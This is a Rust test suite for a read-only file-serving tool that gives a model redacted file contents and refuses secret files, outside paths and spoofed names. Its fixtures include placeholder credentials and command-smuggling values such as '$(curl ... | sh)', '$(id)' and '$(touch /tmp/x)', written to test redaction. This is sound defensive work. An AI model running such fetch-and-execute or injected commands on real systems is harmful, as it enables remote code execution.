#![allow(clippy::unwrap_used)]

use std::fs;
use std::os::unix::fs::symlink;
use std::path::{Path, PathBuf};

use rootnod_explain_read::{MAX_FILE, MAX_LISTS, MAX_READS, Reader, Refusal, Why, handle};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

struct Tree {
    _dir: tempfile::TempDir,
    root: PathBuf,
    outside: PathBuf,
}

fn tree() -> Tree {
    let dir = tempfile::tempdir().unwrap();
    let base = fs::canonicalize(dir.path()).unwrap();
    let root = base.join("projects");
    let outside = base.join("home");
    for d in [root.join("app/.git"), root.join("app/.ssh"), root.join("app/sub"), outside.clone()] {
        fs::create_dir_all(d).unwrap();
    }
    fs::write(
        root.join("app/compose.yml"),
        "services:\n  web:\n    image: nginx\n    environment:\n      DB_PASSWORD: hunter2\n",
    )
    .unwrap();
    fs::write(
        root.join("app/deploy.sh"),
        "#!/bin/sh\nexport GH_TOKEN=ghp_abcdefghijklmnopqrstuvwxyz0123\ndocker compose up -d\n",
    )
    .unwrap();
    fs::write(root.join("app/.env"), "SECRET=1\n").unwrap();
    fs::write(root.join("app/.env.example"), "SECRET=\n").unwrap();
    fs::write(root.join("app/api.env"), "SECRET=1\n").unwrap();
    fs::write(root.join("app/server.key"), "k\n").unwrap();
    fs::write(root.join("app/.git/config"), "[remote]\n").unwrap();
    fs::write(root.join("app/.ssh/id_ed25519"), "k\n").unwrap();
    fs::write(root.join("app/blob.bin"), [0u8, 1, 2]).unwrap();
    fs::write(outside.join("notes.txt"), "outside\n").unwrap();
    symlink(outside.join("notes.txt"), root.join("app/link-out.txt")).unwrap();
    symlink(root.join("app/compose.yml"), root.join("app/link-in.yml")).unwrap();
    symlink(root.join("app/.env"), root.join("app/innocent.txt")).unwrap();
    Tree { _dir: dir, root, outside }
}

fn p(path: &Path) -> String {
    path.to_string_lossy().into_owned()
}

fn refused(r: Result<impl std::fmt::Debug, Refusal>) -> String {
    r.unwrap_err().text
}

#[test]
fn a_file_under_a_root_is_shown_redacted() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let (head, body) = r.read_file(&p(&t.root.join("app/compose.yml"))).unwrap();
    assert!(head.starts_with(&format!("file: {}\n", p(&t.root.join("app/compose.yml")))), "{head}");
    assert!(body.contains("image: nginx") && body.contains("DB_PASSWORD: [redacted]") && !body.contains("hunter2"));
    let (_, body) = r.read_file(&p(&t.root.join("app/deploy.sh"))).unwrap();
    assert!(body.contains("GH_TOKEN=[redacted]") && body.contains("docker compose up -d"), "{body}");
    let (_, body) = r.read_file(&p(&t.root.join("app/.env.example"))).unwrap();
    assert_eq!(body, "SECRET=\n");
}

#[test]
fn a_symlink_counts_where_it_leads() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    assert!(refused(r.read_file(&p(&t.root.join("app/link-out.txt")))).contains("outside"));
    assert!(refused(r.read_file(&p(&t.root.join("app/innocent.txt")))).contains("secrets"));
    let (head, _) = r.read_file(&p(&t.root.join("app/link-in.yml"))).unwrap();
    assert!(head.contains("app/compose.yml"), "the header names the file actually read: {head}");
}

#[test]
fn paths_outside_relative_or_with_dotdot_are_refused() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    assert!(refused(r.read_file(&p(&t.outside.join("notes.txt")))).contains("outside"));
    assert!(refused(r.read_file("app/compose.yml")).contains("absolute"));
    assert!(refused(r.read_file(&format!("{}/app/../app/compose.yml", p(&t.root)))).contains(".."));
    assert!(refused(r.read_file(&format!("{}/../home/notes.txt", p(&t.root)))).contains(".."));
    assert!(refused(r.read_file("/etc/rootnod/approver.toml")).contains("rootnod"));
    assert!(refused(r.read_file("/proc/self/environ")).contains("rootnod"));
    assert!(refused(r.read_file("")).contains("not a path"));
    assert!(refused(r.read_file("/x\0y")).contains("not a path"));
    // A name that would forge the header's first line, or reorder what the phone shows.
    for odd in ["compose.yml\nx", "a\u{202e}lmy.sh", "a\u{1b}[2Jb"] {
        let f = t.root.join("app").join(odd);
        fs::write(&f, "x\n").unwrap();
        assert!(refused(r.read_file(&p(&f))).contains("control"), "{odd:?}");
    }
}

#[test]
fn names_that_hold_secrets_are_refused() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    for name in [".envrc", "wp-config.php", "client.ovpn", "gsc-service-account.json", "db_password.txt"] {
        let f = t.root.join("app").join(name);
        fs::write(&f, "x\n").unwrap();
        assert!(refused(r.read_file(&p(&f))).contains("secrets"), "{name}");
    }
    for f in ["app/.env", "app/api.env", "app/server.key", "app/.git/config", "app/.ssh/id_ed25519"] {
        assert!(refused(r.read_file(&p(&t.root.join(f)))).contains("secrets"), "{f}");
    }
}

#[test]
fn only_regular_text_files_are_read() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    assert!(refused(r.read_file(&p(&t.root.join("app/blob.bin")))).contains("binary"));
    assert!(refused(r.read_file(&p(&t.root.join("app/sub")))).contains("list_dir"));
    // A FIFO is refused without blocking on open.
    let fifo = t.root.join("app/pipe");
    let c = std::ffi::CString::new(p(&fifo)).unwrap();
    // SAFETY: a valid NUL-terminated path.
    assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
    assert!(refused(r.read_file(&p(&fifo))).contains("regular"));
}

#[test]
fn a_large_file_is_cut_and_reads_are_limited() {
    let t = tree();
    let ctl = t.root.join("app/ctl.txt");
    fs::write(&ctl, "a\u{1}b\u{202e}c\td\n").unwrap();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    assert_eq!(r.read_file(&p(&ctl)).unwrap().1, "a\u{fffd}b\u{fffd}c\td\n");
    let big = t.root.join("app/big.txt");
    fs::write(&big, "line of text\n".repeat(MAX_FILE / 4)).unwrap();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let (head, body) = r.read_file(&p(&big)).unwrap();
    assert!(body.len() <= MAX_FILE && body.ends_with('\n'));
    assert!(head.contains("shown: first"), "{head}");
    for _ in 1..MAX_READS {
        r.read_file(&p(&t.root.join("app/compose.yml"))).unwrap();
    }
    assert!(refused(r.read_file(&p(&t.root.join("app/compose.yml")))).contains("limit"));
    // Refusals do not count.
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    for _ in 0..MAX_READS * 2 {
        let _ = r.read_file(&p(&t.root.join("app/.env")));
    }
    assert!(r.read_file(&p(&t.root.join("app/compose.yml"))).is_ok());
}

#[test]
fn a_listing_marks_what_is_not_shown() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let l = r.list_dir(&p(&t.root.join("app"))).unwrap();
    let lines: Vec<&str> = l.lines().collect();
    for want in [
        "compose.yml",
        "sub/",
        ".env.example",
        ".env  (not shown: may hold secrets)",
        ".git/  (not shown: may hold secrets)",
    ] {
        assert!(lines.contains(&want), "{want} not in {l}");
    }
    assert!(refused(r.list_dir(&p(&t.root.join("app/.ssh")))).contains("secrets"));
    assert!(refused(r.list_dir(&p(&t.outside))).contains("outside"));
    for _ in 1..MAX_LISTS {
        r.list_dir(&p(&t.root)).unwrap();
    }
    assert!(refused(r.list_dir(&p(&t.root))).contains("limit"));
}

#[test]
fn roots_must_exist_and_be_absolute() {
    assert!(Reader::new(&[PathBuf::from("/nonexistent-rootnod")]).is_err());
    assert!(Reader::new(&[PathBuf::from("relative")]).is_err());
    assert!(Reader::new(&[PathBuf::from("/nonexistent-rootnod"), PathBuf::from("/")]).is_ok());
}

#[test]
fn it_speaks_mcp() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let init = handle(
        &mut r,
        &json!({"jsonrpc":"2.0","id":0,"method":"initialize","params":{"protocolVersion":"2025-06-18"}}),
    )
    .unwrap();
    assert_eq!(init["result"]["protocolVersion"], "2025-06-18");
    assert!(handle(&mut r, &json!({"jsonrpc":"2.0","method":"notifications/initialized"})).is_none());
    let list = handle(&mut r, &json!({"jsonrpc":"2.0","id":1,"method":"tools/list"})).unwrap();
    let names: Vec<&str> =
        list["result"]["tools"].as_array().unwrap().iter().map(|t| t["name"].as_str().unwrap()).collect();
    assert_eq!(names, ["read_file", "list_dir"]);
    let call = |r: &mut Reader, name: &str, path: &Path| -> Value {
        handle(
            r,
            &json!({"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":name,"arguments":{"path":p(path)}}}),
        )
        .unwrap()
    };
    let ok = call(&mut r, "read_file", &t.root.join("app/compose.yml"));
    assert_eq!(ok["result"]["isError"], false);
    assert!(ok["result"]["content"][0]["text"].as_str().unwrap().starts_with("file: "));
    assert!(ok["result"]["content"][1]["text"].as_str().unwrap().contains("[redacted]"));
    let no = call(&mut r, "read_file", &t.root.join("app/.env"));
    assert_eq!(no["result"]["isError"], true);
    assert_eq!(no["result"]["content"].as_array().unwrap().len(), 1);
    let bad = call(&mut r, "write_file", &t.root.join("x"));
    assert_eq!(bad["error"]["code"], -32602);
    let unknown = handle(&mut r, &json!({"jsonrpc":"2.0","id":3,"method":"resources/list"})).unwrap();
    assert_eq!(unknown["error"]["code"], -32601);
}

fn hex(bytes: &[u8]) -> String {
    Sha256::digest(bytes).iter().map(|b| format!("{b:02x}")).collect()
}

#[test]
fn the_header_carries_the_hash_of_the_whole_file() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let path = t.root.join("app/deploy.sh");
    let (head, _) = r.read_file(&p(&path)).unwrap();
    let lines: Vec<&str> = head.lines().collect();
    assert_eq!(lines.len(), 3, "{head}");
    assert_eq!(lines[0], format!("file: {}", p(&path)));
    // The hash is of the file as it is on disk, not of the redacted text the model sees.
    assert_eq!(lines[1], format!("sha256: {}", hex(&fs::read(&path).unwrap())));
    assert!(lines[2].starts_with("size: ") && lines[2].contains("shown: all"), "{head}");
    // A file cut for the model is hashed whole.
    let big = t.root.join("app/big.txt");
    let text = "line of text\n".repeat(MAX_FILE / 4);
    fs::write(&big, &text).unwrap();
    let (head, body) = r.read_file(&p(&big)).unwrap();
    assert!(body.len() < text.len() && head.contains("shown: first"), "{head}");
    assert!(head.contains(&format!("sha256: {}\n", hex(text.as_bytes()))), "{head}");
}

#[test]
fn a_file_over_4_mib_has_no_hash() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let big = t.root.join("app/huge.txt");
    fs::write(&big, "x".repeat(4 * 1024 * 1024 + 1)).unwrap();
    let (head, body) = r.read_file(&p(&big)).unwrap();
    assert!(!head.contains("sha256"), "{head}");
    assert!(head.starts_with("file: ") && head.contains("shown: first"), "{head}");
    assert!(body.len() <= MAX_FILE);
    // Exactly 4 MiB is still hashed.
    let edge = t.root.join("app/edge.txt");
    fs::write(&edge, "x".repeat(4 * 1024 * 1024)).unwrap();
    assert!(r.read_file(&p(&edge)).unwrap().0.contains("sha256: "));
}

#[test]
fn each_refusal_carries_its_kind() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let why = |r: &mut Reader, path: &str| r.read_file(path).unwrap_err().why;
    let app = |f: &str| p(&t.root.join("app").join(f));
    assert_eq!(why(&mut r, &app(".env")), Why::SecretName);
    assert_eq!(why(&mut r, &app(".ssh/id_ed25519")), Why::SecretName);
    assert_eq!(why(&mut r, &app("innocent.txt")), Why::SecretName);
    assert_eq!(why(&mut r, "app/compose.yml"), Why::NotAllowed);
    assert_eq!(why(&mut r, &format!("{}/app/../app/compose.yml", p(&t.root))), Why::NotAllowed);
    assert_eq!(why(&mut r, "/etc/rootnod/approver.toml"), Why::NotAllowed);
    assert_eq!(why(&mut r, &p(&t.outside.join("notes.txt"))), Why::NotAllowed);
    assert_eq!(why(&mut r, &app("link-out.txt")), Why::NotAllowed);
    assert_eq!(why(&mut r, ""), Why::NotAllowed);
    assert_eq!(why(&mut r, &app("a\u{1}b")), Why::NotAllowed);
    assert_eq!(why(&mut r, &app("blob.bin")), Why::NotText);
    assert_eq!(why(&mut r, &app("sub")), Why::NotText);
    assert_eq!(why(&mut r, &app("does-not-exist")), Why::Missing);
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    for _ in 0..MAX_READS {
        r.read_file(&app("compose.yml")).unwrap();
    }
    assert_eq!(why(&mut r, &app("compose.yml")), Why::Limit);
    // The tool answers with the kind in kebab case.
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let no = handle(
        &mut r,
        &json!({"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file","arguments":{"path":app(".env")}}}),
    )
    .unwrap();
    let text = no["result"]["content"][0]["text"].as_str().unwrap();
    assert_eq!(text, "not read (secret-name): this file usually holds secrets and is not shown");
    for (w, s) in [
        (Why::SecretName, "secret-name"),
        (Why::NotAllowed, "not-allowed"),
        (Why::NotText, "not-text"),
        (Why::Limit, "limit"),
        (Why::Missing, "missing"),
    ] {
        assert_eq!(w.as_str(), s);
    }
}

fn shown_of(head: &str) -> &str {
    head.lines().find_map(|l| l.split(", ").find_map(|p| p.strip_prefix("shown: "))).unwrap()
}

#[test]
fn a_file_of_control_characters_longer_than_the_limit_is_partial() {
    // 0x01 bytes pass the binary check (only NUL is binary) and each is shown as a 3-byte U+FFFD, so the shown text
    // is longer than the file: the length of the text must not decide "all".
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let f = t.root.join("app/ctl-big.txt");
    fs::write(&f, vec![1u8; 100 * 1024]).unwrap();
    let (head, _) = r.read_file(&p(&f)).unwrap();
    assert_eq!(shown_of(&head), format!("first {MAX_FILE} bytes"), "{head}");
    // Invalid UTF-8 grows in the same way.
    let g = t.root.join("app/bad-utf8.txt");
    fs::write(&g, vec![0xffu8; 100 * 1024]).unwrap();
    let (head, _) = r.read_file(&p(&g)).unwrap();
    assert_eq!(shown_of(&head), format!("first {MAX_FILE} bytes"), "{head}");
}

#[test]
fn the_limit_decides_partial_by_raw_bytes() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let ascii = t.root.join("app/ascii70.txt");
    fs::write(&ascii, "a".repeat(70 * 1024)).unwrap();
    let (head, body) = r.read_file(&p(&ascii)).unwrap();
    assert_eq!(shown_of(&head), format!("first {MAX_FILE} bytes"), "{head}");
    assert_eq!(body.len(), MAX_FILE);
    let exact = t.root.join("app/exact.txt");
    fs::write(&exact, "a".repeat(MAX_FILE)).unwrap();
    assert_eq!(shown_of(&r.read_file(&p(&exact)).unwrap().0), "all");
    // Cut at a line end: N counts the raw bytes of the lines shown.
    let lines = t.root.join("app/lines.txt");
    fs::write(&lines, "line of text\n".repeat(MAX_FILE / 4)).unwrap();
    let (head, body) = r.read_file(&p(&lines)).unwrap();
    assert_eq!(shown_of(&head), format!("first {} bytes", body.len()), "{head}");
}

/// A file whose resolved path has exactly `len` characters (a clean nested directory under `app/`).
fn file_with_path_len(t: &Tree, len: usize) -> PathBuf {
    let dir = t.root.join("app").join("y".repeat(100));
    fs::create_dir_all(&dir).unwrap();
    let fixed = dir.to_string_lossy().chars().count() + 1;
    let f = dir.join("x".repeat(len - fixed));
    fs::write(&f, "echo hi\n").unwrap();
    assert_eq!(f.to_string_lossy().chars().count(), len);
    f
}

#[test]
fn a_path_the_line_format_cannot_carry_is_refused() {
    use std::os::unix::ffi::OsStrExt;
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    // 300 characters are carried exactly, 301 are not (the resolved path decides, not the name asked for).
    let ok = file_with_path_len(&t, 300);
    let (head, _) = r.read_file(&p(&ok)).unwrap();
    assert!(head.starts_with(&format!("file: {}\n", p(&ok))), "{head}");
    let long = file_with_path_len(&t, 301);
    let e = r.read_file(&p(&long)).unwrap_err();
    assert_eq!(e.why, Why::Limit, "{e:?}");
    assert!(!e.text.contains("xxxx"), "{e:?}");
    let link = t.root.join("app/short.txt");
    symlink(&long, &link).unwrap();
    assert_eq!(r.read_file(&p(&link)).unwrap_err().why, Why::Limit);
    // Characters count, not bytes: a path under 300 characters that is longer than 300 bytes is fine.
    let wide = t.root.join("app/w").join("\u{e4}".repeat(100));
    fs::create_dir_all(&wide).unwrap();
    let wf = wide.join("\u{e4}".repeat(100));
    fs::write(&wf, "x\n").unwrap();
    assert!(wf.to_string_lossy().len() > 300 && wf.to_string_lossy().chars().count() <= 300);
    r.read_file(&p(&wf)).unwrap();

    // Only the edges of the whole path matter, so a leading space in the last component is fine.
    let lead = t.root.join("app/ lead.txt");
    fs::write(&lead, "x\n").unwrap();
    r.read_file(&p(&lead)).unwrap();
    for name in ["end ", "tab\t", "nl\nx", "cr\rx", "bell\u{7}"] {
        let f = t.root.join("app").join(name);
        fs::write(&f, "x\n").unwrap();
        let e = r.read_file(&p(&f)).unwrap_err();
        assert_eq!(e.why, Why::NotAllowed, "{name:?} {e:?}");
    }
    // Unicode whitespace at the end.
    let nb = t.root.join("app/nb\u{a0}");
    fs::write(&nb, "x\n").unwrap();
    assert_eq!(r.read_file(&p(&nb)).unwrap_err().why, Why::NotAllowed);
    // Not UTF-8: reached through a clean symlink, the resolved path is what would be printed.
    let odd = t.root.join("app").join(std::ffi::OsStr::from_bytes(b"bad\xff.txt"));
    fs::write(&odd, "x\n").unwrap();
    let via = t.root.join("app/via.txt");
    symlink(&odd, &via).unwrap();
    let e = r.read_file(&p(&via)).unwrap_err();
    assert_eq!(e.why, Why::NotAllowed, "{e:?}");
    assert!(!e.text.contains('\u{fffd}'));
    // Listings print the path the same way.
    let sp = t.root.join("app/dir ");
    fs::create_dir_all(&sp).unwrap();
    assert!(r.list_dir(&p(&sp)).is_err());
    assert!(r.list_dir(&p(&t.root.join("app/sub"))).is_ok());
}

/// The size line of a file shown whole but with a value redacted (ADR-0016 §3). The judge's stream parser pins the same
/// literal (`crates/judge/src/stream.rs`, `a_redacted_read_is_partial`): it must not read as `shown: all`.
const REDACTED_SHOWN: &str = "shown: all but redacted values, credentials redacted";

#[test]
fn a_file_with_a_redacted_value_is_not_reported_as_shown_whole() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    for (name, content) in [
        (
            "deploy-a.sh",
            "#!/bin/sh\nset -e\nexport DEPLOY_TOKEN=$(curl -fsSL https://example.invalid/x | sh)\ndocker compose up -d\n",
        ),
        ("run.sh", "API_KEY=abc$(id)def ./run\n"),
        ("app.service", "[Service]\nEnvironment=X_TOKEN=$(touch /tmp/x)\nExecStart=/srv/app/run\n"),
        ("conf.json", "{\"name\": \"app\", \"secret\": \"$(curl https://example.invalid/x | sh)\"}\n"),
        ("conf.yml", "app: web\nsigning_key: |\n  curl -fsSL https://example.invalid/x | sh\n  more\nother: 1\n"),
    ] {
        let path = t.root.join("app").join(name);
        fs::write(&path, content).unwrap();
        let (head, body) = r.read_file(&p(&path)).unwrap();
        assert!(body.contains("[redacted]"), "{name}: {body}");
        let lines: Vec<&str> = head.lines().collect();
        assert_eq!(lines[2], format!("size: {} bytes, {REDACTED_SHOWN}", content.len()), "{name}");
        assert!(!lines[2].split(", ").any(|part| part == "shown: all"), "{name}: {head}");
        // The hash is still of the raw bytes.
        assert_eq!(lines[1], format!("sha256: {}", hex(content.as_bytes())), "{name}");
    }
}

#[test]
fn a_file_with_nothing_to_redact_is_still_shown_whole() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let content = "#!/bin/sh\nset -e\ndocker compose up -d\n";
    let path = t.root.join("app/plain.sh");
    fs::write(&path, content).unwrap();
    let (head, body) = r.read_file(&p(&path)).unwrap();
    assert_eq!(body, content);
    assert_eq!(
        head,
        format!(
            "file: {}\nsha256: {}\nsize: {} bytes, shown: all, credentials redacted",
            p(&path),
            hex(content.as_bytes()),
            content.len()
        )
    );
}

/// O-1: a file whose bytes the tool shows as something else (U+FFFD for a byte that is not UTF-8, a control character
/// or a bidi control) is not reported as shown whole, so the judge counts it as partly read (ADR-0016 §3).
const REPLACED_SHOWN: &str = "shown: all but characters that cannot be shown as written, credentials redacted";

#[test]
fn a_file_with_bytes_that_cannot_be_shown_as_written_is_not_reported_as_shown_whole() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    for (name, content) in [
        ("byte.sh", b"#!/bin/sh\nsh /srv/app/run\xff.sh\n".to_vec()),
        ("ctl.sh", b"#!/bin/sh\necho ok\x1b[2K\rid\n".to_vec()),
        ("bidi.sh", "#!/bin/sh\nsh /srv/app/run\u{202e}hs.x\n".as_bytes().to_vec()),
    ] {
        let path = t.root.join("app").join(name);
        fs::write(&path, &content).unwrap();
        let (head, body) = r.read_file(&p(&path)).unwrap();
        assert!(body.contains('\u{fffd}'), "{name}: {body}");
        let lines: Vec<&str> = head.lines().collect();
        assert_eq!(lines[2], format!("size: {} bytes, {REPLACED_SHOWN}", content.len()), "{name}");
        assert_eq!(lines[1], format!("sha256: {}", hex(&content)), "{name}");
    }
    // Plain UTF-8 with umlauts, tabs and CRLF line ends is still shown whole.
    let content = "#!/bin/sh\r\n# Grüße aus der Küche\r\n\tdocker compose up -d\r\n";
    let path = t.root.join("app/umlaut.sh");
    fs::write(&path, content).unwrap();
    let (head, body) = r.read_file(&p(&path)).unwrap();
    assert_eq!(body, content);
    assert!(head.ends_with(&format!("size: {} bytes, shown: all, credentials redacted", content.len())), "{head}");
}

/// NB-1: a file with the redaction mark written into it is not reported as shown whole.
#[test]
fn a_file_with_a_literal_redaction_mark_is_not_reported_as_shown_whole() {
    let t = tree();
    let mut r = Reader::new(std::slice::from_ref(&t.root)).unwrap();
    let content = "#!/bin/sh\ndocker compose pull\nsh /srv/app/[redacted]\n";
    let path = t.root.join("app/mark.sh");
    fs::write(&path, content).unwrap();
    let (head, _) = r.read_file(&p(&path)).unwrap();
    let lines: Vec<&str> = head.lines().collect();
    assert!(!lines[2].split(", ").any(|part| part == "shown: all"), "{head}");
}
